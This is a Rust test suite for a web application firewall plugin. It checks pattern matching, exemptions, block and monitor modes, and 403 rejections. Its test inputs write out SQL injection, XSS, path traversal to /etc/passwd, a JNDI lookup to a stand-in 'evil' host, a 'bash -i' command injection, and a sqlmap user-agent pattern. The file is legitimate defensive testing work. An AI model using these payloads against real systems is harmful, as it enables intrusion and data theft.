use super::*;

struct OkRoute;

impl ServerHook for OkRoute {
    async fn new(_: &mut Stream, _: &mut Context) -> Self {
        Self
    }

    async fn handle(self, _: &mut Stream, ctx: &mut Context) -> Status {
        ctx.get_mut_response()
            .set_status_code(HttpStatus::Ok.code())
            .set_body(b"ok".as_slice());
        Status::Continue
    }
}

struct SendResp;

impl ServerHook for SendResp {
    async fn new(_: &mut Stream, _: &mut Context) -> Self {
        Self
    }

    async fn handle(self, stream: &mut Stream, ctx: &mut Context) -> Status {
        let _: Result<(), ResponseError> = ctx.try_send_response(stream).await;
        Status::Continue
    }
}

async fn make_connected_stream() -> (Stream, TcpStream) {
    let listener: TcpListener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr: SocketAddr = listener.local_addr().unwrap();
    let client: TcpStream = TcpStream::connect(addr).await.unwrap();
    let (server_sock, _): (TcpStream, SocketAddr) = listener.accept().await.unwrap();
    let stream: Stream = Stream::new(server_sock, RequestConfig::default(), false);
    (stream, client)
}

async fn send_raw_http(addr: SocketAddr, raw: &[u8]) -> String {
    let mut sock: TcpStream = TcpStream::connect(addr).await.unwrap();
    sock.write_all(raw).await.unwrap();
    sock.shutdown().await.unwrap();
    let mut buf: Vec<u8> = Vec::new();
    let _: usize = timeout(Duration::from_secs(5), sock.read_to_end(&mut buf))
        .await
        .unwrap()
        .unwrap();
    String::from_utf8_lossy(&buf).into_owned()
}

#[test]
fn test_waf_helpers_display_and_dfa_edge_cases() {
    assert_eq!(hex_nibble(b'0'), Some(0));
    assert_eq!(hex_nibble(b'9'), Some(9));
    assert_eq!(hex_nibble(b'a'), Some(10));
    assert_eq!(hex_nibble(b'f'), Some(15));
    assert_eq!(hex_nibble(b'A'), Some(10));
    assert_eq!(hex_nibble(b'F'), Some(15));
    assert_eq!(hex_nibble(b'g'), None);
    assert_eq!(normalize_prefix(""), "/");
    assert_eq!(normalize_prefix("/"), "/");
    assert_eq!(normalize_prefix("api/v1/"), "/api/v1");
    assert_eq!(normalize_prefix("/health/"), "/health");
    assert!(prefix_matches("/anything", "/"));
    assert!(!prefix_matches("relative", "/"));
    assert!(prefix_matches("/api", "/api"));
    assert!(prefix_matches("/api/v1", "/api"));
    assert!(!prefix_matches("/apiv2", "/api"));
    assert!(!prefix_matches("/other", "/api"));
    assert_eq!(format!("{}", WafCategory::SqlInjection), "sqli");
    assert_eq!(format!("{}", WafCategory::CrossSiteScripting), "xss");
    assert_eq!(format!("{}", WafCategory::PathTraversal), "path-traversal");
    assert_eq!(format!("{}", WafCategory::CommandInjection), "cmdi");
    assert_eq!(format!("{}", WafCategory::SsrfOrXxe), "ssrf-xxe");
    assert_eq!(format!("{}", WafCategory::ScannerUserAgent), "scanner-ua");
    assert_eq!(format!("{}", WafCategory::Custom), "custom");
    assert_eq!(format!("{}", WafLocation::Path), "path");
    assert_eq!(format!("{}", WafLocation::Query), "query");
    assert_eq!(format!("{}", WafLocation::Header), "header");
    assert_eq!(format!("{}", WafLocation::UserAgent), "user-agent");
    assert_eq!(format!("{}", WafLocation::Body), "body");
    let empty_dfa: AhoCorasickDfa =
        AhoCorasickDfa::compile(&[("empty".to_owned(), String::new(), WafCategory::Custom)]);
    assert!(empty_dfa.is_empty());
    assert_eq!(empty_dfa.rule_count(), 0);
    assert_eq!(empty_dfa.state_count(), 1);
    assert!(empty_dfa.find_raw(b"abc").is_none());
    assert!(empty_dfa.find_decoded(b"abc", true).is_none());
    let dfa: AhoCorasickDfa = AhoCorasickDfa::compile(&[
        ("r-long".to_owned(), "abcd".to_owned(), WafCategory::Custom),
        ("r-dup".to_owned(), "abcd".to_owned(), WafCategory::Custom),
        ("r-suf".to_owned(), "bc".to_owned(), WafCategory::Custom),
        ("r-pct".to_owned(), "%zz".to_owned(), WafCategory::Custom),
        ("r-utf8".to_owned(), "éx".to_owned(), WafCategory::Custom),
    ]);
    assert_eq!(dfa.rule_count(), 5);
    assert!(dfa.state_count() > 1);
    assert!(dfa.find_raw(b"").is_none());
    assert!(dfa.find_decoded(b"", false).is_none());
    assert_eq!(dfa.find_raw(b"xxABCD").unwrap().id, "r-suf");
    assert_eq!(
        dfa.find_raw("xxxx_zzzz_0000_1111_éx".as_bytes())
            .unwrap()
            .id,
        "r-utf8"
    );
    assert!(dfa.find_raw(b"zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz").is_none());
    assert_eq!(dfa.find_decoded(b"a%62%43", false).unwrap().id, "r-suf");
    assert_eq!(
        dfa.find_decoded(b"0123456789abcdef%62%43", false)
            .unwrap()
            .id,
        "r-suf"
    );
    assert_eq!(
        dfa.find_decoded(b"0123456789abcdef+a%62%43", true)
            .unwrap()
            .id,
        "r-suf"
    );
    assert_eq!(dfa.find_decoded(b"x%zz!", false).unwrap().id, "r-pct");
    assert!(dfa.find_decoded(b"tail%", false).is_none());
    assert!(dfa.find_decoded(b"tail%2", false).is_none());
    assert!(dfa.find_decoded(b"a+b", true).is_none());
}

#[test]
fn test_waf_engine_categories_locations_exemptions_and_modes() {
    let default_engine: WafEngine = WafEngine::new(WafConfig::default());
    assert!(default_engine.rule_count() >= 40);
    assert!(default_engine.state_count() > default_engine.rule_count());
    assert_eq!(default_engine.get_config().get_mode(), WafMode::Block);
    assert!(!default_engine.is_path_exempt("/normal"));
    let mut clean_req: Request = Request::default();
    clean_req.set_path("/api/items".to_owned());
    clean_req
        .get_mut_querys()
        .insert("page".to_owned(), VecDeque::from(vec!["1".to_owned()]));
    clean_req.get_mut_headers().insert(
        USER_AGENT.to_owned(),
        VecDeque::from(vec!["Mozilla/5.0".to_owned()]),
    );
    clean_req.set_body(b"{\"name\":\"hyperlane\"}".to_vec());
    let clean_dec: WafDecision = default_engine.evaluate(&clean_req);
    assert_eq!(clean_dec.get_action(), WafAction::Allow);
    assert!(clean_dec.try_get_matched().is_none());
    let mut path_req: Request = Request::default();
    path_req.set_path("/files/..%2fetc/passwd".to_owned());
    let path_dec: WafDecision = default_engine.evaluate(&path_req);
    assert_eq!(path_dec.get_action(), WafAction::Block);
    let path_hit: WafMatch = path_dec.get_matched();
    assert_eq!(path_hit.get_category(), WafCategory::PathTraversal);
    assert_eq!(path_hit.get_location(), WafLocation::Path);
    assert!(!path_hit.get_rule_id().is_empty());
    let mut qkey_req: Request = Request::default();
    qkey_req.set_path("/search".to_owned());
    qkey_req.get_mut_querys().insert(
        "union+select".to_owned(),
        VecDeque::from(vec!["1".to_owned()]),
    );
    let qkey_dec: WafDecision = default_engine.evaluate(&qkey_req);
    assert_eq!(qkey_dec.get_action(), WafAction::Block);
    assert_eq!(qkey_dec.get_matched().get_location(), WafLocation::Query);
    assert_eq!(
        qkey_dec.get_matched().get_category(),
        WafCategory::SqlInjection
    );
    let mut qval_req: Request = Request::default();
    qval_req.set_path("/search".to_owned());
    qval_req.get_mut_querys().insert(
        "q".to_owned(),
        VecDeque::from(vec!["%3cScRiPt%3ealert(1)".to_owned()]),
    );
    let qval_dec: WafDecision = default_engine.evaluate(&qval_req);
    assert_eq!(qval_dec.get_action(), WafAction::Block);
    assert_eq!(
        qval_dec.get_matched().get_category(),
        WafCategory::CrossSiteScripting
    );
    assert_eq!(qval_dec.get_matched().get_location(), WafLocation::Query);
    let mut ua_req: Request = Request::default();
    ua_req.set_path("/".to_owned());
    ua_req.get_mut_headers().insert(
        USER_AGENT.to_owned(),
        VecDeque::from(vec!["sqlmap/1.7".to_owned()]),
    );
    let ua_dec: WafDecision = default_engine.evaluate(&ua_req);
    assert_eq!(ua_dec.get_action(), WafAction::Block);
    assert_eq!(
        ua_dec.get_matched().get_category(),
        WafCategory::ScannerUserAgent
    );
    assert_eq!(ua_dec.get_matched().get_location(), WafLocation::UserAgent);
    let mut hdr_req: Request = Request::default();
    hdr_req.set_path("/".to_owned());
    hdr_req.get_mut_headers().insert(
        "x-forwarded-for".to_owned(),
        VecDeque::from(vec!["${jndi:ldap://evil/a}".to_owned()]),
    );
    let hdr_dec: WafDecision = default_engine.evaluate(&hdr_req);
    assert_eq!(hdr_dec.get_action(), WafAction::Block);
    assert_eq!(hdr_dec.get_matched().get_category(), WafCategory::SsrfOrXxe);
    assert_eq!(hdr_dec.get_matched().get_location(), WafLocation::Header);
    let mut body_req: Request = Request::default();
    body_req.set_path("/submit".to_owned());
    body_req.set_body(b"cmd=ok; bash -i".to_vec());
    let body_dec: WafDecision = default_engine.evaluate(&body_req);
    assert_eq!(body_dec.get_action(), WafAction::Block);
    assert_eq!(
        body_dec.get_matched().get_category(),
        WafCategory::CommandInjection
    );
    assert_eq!(body_dec.get_matched().get_location(), WafLocation::Body);
    let snap: WafMetricsSnapshot = default_engine.metrics();
    assert_eq!(snap.get_inspected_total(), 7);
    assert_eq!(snap.get_blocked_total(), 6);
    assert_eq!(snap.get_monitored_total(), 0);
    assert_eq!(snap.get_exempt_total(), 0);
    let cfg_custom: WafConfig = WafConfig::default()
        .with_mode(WafMode::Monitor)
        .with_sqli(false)
        .with_xss(false)
        .with_path_traversal(false)
        .with_cmd_injection(false)
        .with_ssrf_xxe(false)
        .with_scanner_ua(false)
        .with_inspect_path(false)
        .with_inspect_query(false)
        .with_inspect_headers(false)
        .with_inspect_body(true)
        .with_max_body_inspect_bytes(16)
        .with_exempt_path("/p1")
        .with_exempt_path("/p2")
        .with_exempt_path("/p3")
        .with_exempt_path("/p4")
        .with_exempt_path("/p5")
        .with_exempt_prefix("/internal/")
        .with_custom_rule(WafRule::new(
            "custom-secret",
            "forbidden-token",
            WafCategory::Custom,
        ))
        .with_reject_response(
            HttpStatus::Forbidden,
            "application/json",
            b"{\"blocked\":true}".to_vec(),
        );
    let mon_engine: WafEngine = WafEngine::new(cfg_custom);
    assert_eq!(mon_engine.rule_count(), 1);
    let mut ex1: Request = Request::default();
    ex1.set_path("/p5".to_owned());
    assert_eq!(mon_engine.evaluate(&ex1).get_action(), WafAction::Exempt);
    let mut ex2: Request = Request::default();
    ex2.set_path("/internal/status".to_owned());
    assert_eq!(mon_engine.evaluate(&ex2).get_action(), WafAction::Exempt);
    let mut trunc_req: Request = Request::default();
    trunc_req.set_path("/other".to_owned());
    trunc_req.set_body(b"0123456789abcdef_forbidden-token".to_vec());
    assert_eq!(
        mon_engine.evaluate(&trunc_req).get_action(),
        WafAction::Allow
    );
    let mut mon_hit_req: Request = Request::default();
    mon_hit_req.set_path("/other".to_owned());
    mon_hit_req.set_body(b"forbidden-token".to_vec());
    let mon_dec: WafDecision = mon_engine.evaluate(&mon_hit_req);
    assert_eq!(mon_dec.get_action(), WafAction::Monitor);
    assert_eq!(mon_dec.get_matched().get_rule_id(), "custom-secret");
    let mon_snap: WafMetricsSnapshot = mon_engine.metrics();
    assert_eq!(mon_snap.get_exempt_total(), 2);
    assert_eq!(mon_snap.get_monitored_total(), 1);
    assert_eq!(mon_snap.get_inspected_total(), 2);
    let small_ex_engine: WafEngine = WafEngine::new(
        WafConfig::default()
            .with_inspect_body(false)
            .with_max_body_inspect_bytes(0)
            .with_exempt_path("/healthz"),
    );
    assert!(small_ex_engine.is_path_exempt("/healthz"));
    assert!(!small_ex_engine.is_path_exempt("/api"));
    let mut no_body_req: Request = Request::default();
    no_body_req.set_path("/ok".to_owned());
    no_body_req.set_body(b"union select * from users".to_vec());
    assert_eq!(
        small_ex_engine.evaluate(&no_body_req).get_action(),
        WafAction::Allow
    );
    let unbounded_engine: WafEngine =
        WafEngine::new(WafConfig::default().with_max_body_inspect_bytes(0));
    assert_eq!(
        unbounded_engine.evaluate(&no_body_req).get_action(),
        WafAction::Block
    );
    let local_slot: OnceLock<WafPlugin> = OnceLock::new();
    let local_plugin: &WafPlugin = WafPlugin::init_in(&local_slot, WafConfig::default());
    assert!(local_plugin.get_engine().rule_count() > 0);
}

#[tokio::test]
async fn test_waf_hook_lifecycle_and_end_to_end_server() {
    let (mut stream, mut client): (Stream, TcpStream) = make_connected_stream().await;
    let mut ctx: Context = Context::default();
    ctx.get_mut_request().set_path("/clean".to_owned());
    assert!(WafPlugin::get().is_none());
    assert!(WafPlugin::metrics().is_none());
    assert_eq!(
        WafHook::try_handle_sync(&mut stream, &mut ctx),
        Some(Status::Continue)
    );
    let uninit_hook: WafHook = WafHook::new(&mut stream, &mut ctx).await;
    assert_eq!(
        uninit_hook.handle(&mut stream, &mut ctx).await,
        Status::Continue
    );
    let _: &'static WafPlugin = WafPlugin::init(WafConfig::default().with_exempt_path("/bypass"));
    assert!(WafPlugin::get().is_some());
    assert!(WafPlugin::metrics().is_some());
    assert_eq!(
        WafHook::try_handle_sync(&mut stream, &mut ctx),
        Some(Status::Continue)
    );
    assert!(WafEngine::get_match(&ctx).is_none());
    let direct_clean_hook: WafHook = WafHook::new(&mut stream, &mut ctx).await;
    assert_eq!(
        direct_clean_hook.handle(&mut stream, &mut ctx).await,
        Status::Continue
    );
    let mut bad_ctx: Context = Context::default();
    bad_ctx
        .get_mut_request()
        .set_path("/items".to_owned())
        .set_body(b"<script>alert(1)</script>".to_vec());
    assert_eq!(WafHook::try_handle_sync(&mut stream, &mut bad_ctx), None);
    let stashed_match: WafMatch = WafEngine::get_match(&bad_ctx).unwrap();
    assert_eq!(
        stashed_match.get_category(),
        WafCategory::CrossSiteScripting
    );
    let reject_hook: WafHook = WafHook::new(&mut stream, &mut bad_ctx).await;
    assert_eq!(
        reject_hook.handle(&mut stream, &mut bad_ctx).await,
        Status::Reject
    );
    let mut h1_buf: [u8; 512] = [0u8; 512];
    let n: usize = client.read(&mut h1_buf).await.unwrap();
    let h1_text: String = String::from_utf8_lossy(&h1_buf[..n]).into_owned();
    assert!(h1_text.starts_with("HTTP/1.1 403 Forbidden"));
    let mut direct_bad_h2_ctx: Context = Context::default();
    direct_bad_h2_ctx
        .get_mut_request()
        .set_version(HttpVersion::Http2)
        .set_path("/items".to_owned())
        .set_body(b"1 union select password".to_vec());
    let h2_hook: WafHook = WafHook::new(&mut stream, &mut direct_bad_h2_ctx).await;
    assert_eq!(
        h2_hook.handle(&mut stream, &mut direct_bad_h2_ctx).await,
        Status::Reject
    );
    assert_eq!(
        direct_bad_h2_ctx.get_response().get_status_code(),
        HttpStatus::Forbidden.code()
    );
    assert!(WafEngine::get_match(&direct_bad_h2_ctx).is_some());
    let probe_listener: TcpListener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr: SocketAddr = probe_listener.local_addr().unwrap();
    drop(probe_listener);
    let mut server: Server = Server::default();
    let mut server_cfg: ServerConfig = ServerConfig::default();
    server_cfg
        .set_address(addr.to_string())
        .set_protocol(ServerProtocol::Http1);
    server
        .server_config(server_cfg)
        .request_middleware::<WafHook>()
        .route::<OkRoute>("/api/test")
        .route::<OkRoute>("/bypass")
        .response_middleware::<SendResp>();
    let control: ServerControlHook = server.run().await.unwrap();
    let ok_resp: String = send_raw_http(
        addr,
        b"GET /api/test?name=alice HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(ok_resp.starts_with("HTTP/1.1 200 OK"));
    assert!(ok_resp.ends_with("ok"));
    let blocked_resp: String = send_raw_http(
        addr,
        b"GET /api/test?q=1%27%20or%20%271%27=%271 HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(blocked_resp.starts_with("HTTP/1.1 403 Forbidden"));
    let exempt_resp: String = send_raw_http(
        addr,
        b"GET /bypass?q=%3cscript%3e HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert!(exempt_resp.starts_with("HTTP/1.1 200 OK"));
    control.shutdown().await;
    control.wait().await;
    let waf_eng_probe: WafEngine = WafEngine::new(WafConfig::default());
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdef", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdefghij", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdef0123456789abcdef", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdef0123+5678", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdefghij", false)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdef0123456789abcdef", false)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456789abcdef0123%2067", false)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"01234567", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456+", true)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"0123456%", false)
            .is_none()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"zzzzzzzzzzzzzzzzzzz%3cscript%3e", false)
            .is_some()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"zzzzzzzzzzzzzzzzzzzunion+select", true)
            .is_some()
    );
    assert!(
        waf_eng_probe
            .payload_dfa
            .find_decoded(b"abc%zzdef", false)
            .is_none()
    );
    assert!(waf_eng_probe.ua_dfa.find_raw(b"curl/8.7.1").is_none());
    assert!(
        waf_eng_probe
            .ua_dfa
            .find_raw(b"zzzzzzzzzzzzzzzzzzzz")
            .is_none()
    );
    assert!(
        waf_eng_probe
            .ua_dfa
            .find_raw(b"zzzzzzzzzzzzzzzzzzsqlmap")
            .is_some()
    );
    let no_ua_eng: WafEngine = WafEngine::new(WafConfig::default().with_scanner_ua(false));
    let mut no_ua_req: Request = Request::default();
    no_ua_req.get_mut_headers().insert(
        "user-agent".to_owned(),
        VecDeque::from(["sqlmap/1.0".to_owned()]),
    );
    assert_eq!(
        no_ua_eng.evaluate(&no_ua_req).get_action(),
        WafAction::Allow
    );
    let mut ka_ctx: Context = Context::default();
    assert!(!take_waf_rejected(&mut ka_ctx));
    ka_ctx
        .get_mut_attributes()
        .insert("other".to_owned(), Arc::new(1u8));
    assert!(!take_waf_rejected(&mut ka_ctx));
    mark_waf_rejected(&mut ka_ctx);
    mark_waf_rejected(&mut ka_ctx);
    assert!(take_waf_rejected(&mut ka_ctx));
    assert!(!take_waf_rejected(&mut ka_ctx));
    let shared_rej: ArcAnySendSync = Arc::clone(
        ka_ctx
            .get_attributes()
            .get(ATTR_WAF_REJECTED_MARKER)
            .unwrap(),
    );
    assert!(!take_waf_rejected(&mut ka_ctx));
    mark_waf_rejected(&mut ka_ctx);
    drop(shared_rej);
    assert!(take_waf_rejected(&mut ka_ctx));
    ka_ctx
        .get_mut_attributes()
        .insert(ATTR_WAF_REJECTED_MARKER.to_owned(), Arc::new(1u8));
    assert!(!take_waf_rejected(&mut ka_ctx));
    mark_waf_rejected(&mut ka_ctx);
    assert!(take_waf_rejected(&mut ka_ctx));
    let m1: WafMatch = WafMatch {
        rule_id: "r1".to_owned(),
        category: WafCategory::SqlInjection,
        location: WafLocation::Path,
    };
    WafEngine::put_match(&mut ka_ctx, m1.clone());
    WafEngine::put_match(&mut ka_ctx, m1.clone());
    let shared_m: ArcAnySendSync = Arc::clone(ka_ctx.get_attributes().get(ATTR_WAF_MATCH).unwrap());
    WafEngine::put_match(&mut ka_ctx, m1.clone());
    drop(shared_m);
    ka_ctx
        .get_mut_attributes()
        .insert(ATTR_WAF_MATCH.to_owned(), Arc::new(1u8));
    WafEngine::put_match(&mut ka_ctx, m1);
    let root_eng: WafEngine = WafEngine::new(WafConfig::default().with_exempt_prefix("/"));
    assert!(root_eng.is_path_exempt("/any"));
    let non_root_eng: WafEngine =
        WafEngine::new(WafConfig::default().with_exempt_prefix("/static"));
    assert!(!non_root_eng.is_path_exempt("/"));
    assert!(!non_root_eng.is_path_exempt("/api"));
    let mut large_ctx: Context = Context::default();
    for i in 0..20usize {
        large_ctx.set_attribute(format!("a-{i}"), i);
    }
    assert!(WafEngine::get_match(&large_ctx).is_none());
    mark_waf_rejected(&mut large_ctx);
    assert!(take_waf_rejected(&mut large_ctx));
    let mut small_other: Context = Context::default();
    small_other.set_attribute("other", 1u8);
    assert!(WafEngine::get_match(&small_other).is_none());

    let short_rule_entries: Vec<(String, String, WafCategory)> = vec![
        (
            "r-one".to_owned(),
            "q".to_owned(),
            WafCategory::SqlInjection,
        ),
        (
            "r-two".to_owned(),
            "ab".to_owned(),
            WafCategory::CrossSiteScripting,
        ),
    ];
    let dfa_one: AhoCorasickDfa = AhoCorasickDfa::compile(&short_rule_entries);
    assert!(dfa_one.find_raw(b"01234567890123456789012345").is_none());
    assert!(dfa_one.find_raw(b"0123456789ax0123456789").is_none());
    assert!(dfa_one.find_raw(b"012345678901234567ax").is_none());
    assert!(dfa_one.find_raw(b"01234567890123456789q").is_some());
    assert!(
        dfa_one
            .find_raw(b"0123456789012345678901234567890q")
            .is_some()
    );
    assert!(dfa_one.find_raw(b"xyz").is_none());
    assert!(dfa_one.find_raw(b"axz").is_none());
    assert!(dfa_one.find_raw(b"abz").is_some());
    assert!(
        dfa_one
            .find_decoded(b"01234567890123456789", false)
            .is_none()
    );
    assert!(dfa_one.find_decoded(b"0123456789%71", false).is_some());

    let two_byte_entries: Vec<(String, String, WafCategory)> = vec![(
        "r-xss".to_owned(),
        "<script".to_owned(),
        WafCategory::CrossSiteScripting,
    )];
    let dfa_two: AhoCorasickDfa = AhoCorasickDfa::compile(&two_byte_entries);
    assert!(dfa_two.find_raw(b"a").is_none());
    assert!(dfa_two.find_decoded(b"a", false).is_none());
    assert!(
        dfa_two
            .find_decoded(b"01234567890123456<scr%69pt", false)
            .is_some()
    );
    assert!(
        dfa_two
            .find_decoded(b"01234567890123456<scr+ipt", true)
            .is_none()
    );
    assert!(
        dfa_two
            .find_decoded(b"01234567890123456<scr", false)
            .is_none()
    );
    assert!(dfa_two.find_raw(b"01234567890123456<scr").is_none());
    assert!(dfa_two.find_raw(b"0123456789<sc_0123456789").is_none());
    assert!(dfa_two.find_raw(b"0123456789<sc_012345678901").is_none());
    assert!(dfa_two.find_raw(b"01234567890123456789012345").is_none());
    assert!(dfa_two.find_raw(b"012345<sc_0123456789").is_none());
    assert!(dfa_two.find_raw(b"012345678901234<sc_").is_none());
}

#[cfg(target_arch = "x86_64")]
#[test]
fn test_waf_dfa_x86_ssse3_and_scalar_parity() {
    let entries: Vec<(String, String, WafCategory)> = vec![(
        "r1".to_owned(),
        "<script".to_owned(),
        WafCategory::CrossSiteScripting,
    )];
    let dfa: AhoCorasickDfa = AhoCorasickDfa::compile(&entries);
    let clean: &[u8] = b"0123456789012345678901234567890123456789";
    let short_clean: &[u8] = b"abc";
    let tiny_clean: &[u8] = b"a";
    let dirty: &[u8] = b"01234567890123456789<script>alert(1)</script>";
    let encoded_pct: &[u8] = b"01234567890123456789%3Cscript%3E";
    let encoded_plus: &[u8] = b"01234567890123456789+<script>";
    let false_pos: &[u8] = b"01234567890123456789<sc_harmless_payload_12345";
    assert!(dfa.find_raw_x86_or_scalar(clean, false).is_none());
    assert!(dfa.find_raw_x86_or_scalar(short_clean, false).is_none());
    assert!(dfa.find_raw_x86_or_scalar(dirty, false).is_some());
    assert!(
        dfa.find_teddy_x86_or_scalar(tiny_clean, true, true, false)
            .is_none()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(clean, false, false, false)
            .is_none()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(clean, true, true, false)
            .is_none()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(false_pos, false, false, false)
            .is_none()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(dirty, false, false, false)
            .is_some()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(encoded_pct, true, false, false)
            .is_some()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(b"%3Cscript%3E", true, false, false)
            .is_some()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(encoded_plus, true, true, false)
            .is_some()
    );
    assert!(
        dfa.find_teddy_x86_or_scalar(b"+<script>", true, true, false)
            .is_some()
    );
    if has_x86_ssse3() {
        assert!(dfa.find_raw_x86_or_scalar(clean, true).is_none());
        assert!(dfa.find_raw_x86_or_scalar(short_clean, true).is_none());
        assert!(dfa.find_raw_x86_or_scalar(dirty, true).is_some());
        assert!(
            dfa.find_teddy_x86_or_scalar(tiny_clean, true, true, true)
                .is_none()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(short_clean, true, true, true)
                .is_none()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(clean, false, false, true)
                .is_none()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(clean, true, true, true)
                .is_none()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(false_pos, false, false, true)
                .is_none()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(dirty, false, false, true)
                .is_some()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(encoded_pct, true, false, true)
                .is_some()
        );
        assert!(
            dfa.find_teddy_x86_or_scalar(encoded_plus, true, true, true)
                .is_some()
        );
    }
}
